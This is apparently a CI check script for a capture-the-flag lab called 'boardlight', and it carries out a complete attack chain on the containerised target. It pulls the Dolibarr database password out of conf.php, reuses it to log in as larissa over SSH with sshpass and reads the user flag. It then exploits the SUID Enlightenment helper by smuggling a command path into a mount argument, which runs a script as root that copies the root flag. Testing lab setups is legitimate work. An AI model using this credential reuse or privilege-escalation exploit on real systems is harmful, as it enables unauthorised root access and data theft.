#!/usr/bin/env bash
set -euo pipefail
target=boardlight-ci
helper=/usr/lib/x86_64-linux-gnu/enlightenment/utils/enlightenment_sys

# The web identity can inspect the real application settings but cannot
# read the next user's Flag or root-owned files.
config="$(docker exec -u www-data "$target" cat /var/www/html/conf/conf.php)"
password="$(printf '%s\n' "$config" | sed -n "s/.*dolibarr_main_db_pass='\([^']*\)'.*/\1/p" | head -1)"
test -n "$password"
echo "::add-mask::$password"
! docker exec -u www-data "$target" test -r /home/larissa/user.txt
! docker exec -u larissa "$target" test -r /root/root.txt

# Prove the reused application DB credential actually authenticates to SSH.
sudo apt-get update -qq
sudo apt-get install -qq -y sshpass >/dev/null
actual_user="$(sshpass -p "$password" ssh -o StrictHostKeyChecking=no \
  -o UserKnownHostsFile=/dev/null -o ConnectTimeout=10 -p 10022 \
  larissa@127.0.0.1 'cat /home/larissa/user.txt' 2>/dev/null)"
expected_user="$(cat labs/boardlight/flags/user.txt)"
test "$actual_user" = "$expected_user"
echo "PASS: Reused application password authenticated as larissa over SSH and returned exact User Flag"

# Isolated disposable CTF target only: verify the genuine local vulnerable
# SUID helper allows its ordinary user to cross the root boundary.
docker exec -u larissa "$target" bash -c '
  set -e
  helper=/usr/lib/x86_64-linux-gnu/enlightenment/utils/enlightenment_sys
  test -u "$helper"
  mkdir -p /tmp/net "/tmp/;/tmp/boardlight-ci-proof"
  printf "%s\n" "#!/bin/sh" "id -u > /tmp/boardlight-ci-proof-uid" "cat /root/root.txt > /tmp/boardlight-ci-proof-flag" "chmod 0644 /tmp/boardlight-ci-proof-uid /tmp/boardlight-ci-proof-flag" > /tmp/boardlight-ci-proof
  chmod 0700 /tmp/boardlight-ci-proof
  "$helper" /bin/mount -o noexec,nosuid,utf8,nodev,iocharset=utf8,utf8=0,utf8=1,uid="$(id -u)", "/dev/../tmp/;/tmp/boardlight-ci-proof" /tmp///net >/dev/null 2>&1 || true
  test "$(cat /tmp/boardlight-ci-proof-uid)" = 0
  test -s /tmp/boardlight-ci-proof-flag
'
actual_root="$(docker exec -u larissa "$target" cat /tmp/boardlight-ci-proof-flag)"
expected_root="$(cat labs/boardlight/flags/root.txt)"
test "$actual_root" = "$expected_root"
echo "PASS: Native Enlightenment helper executed as root and retrieved exact Root Flag"
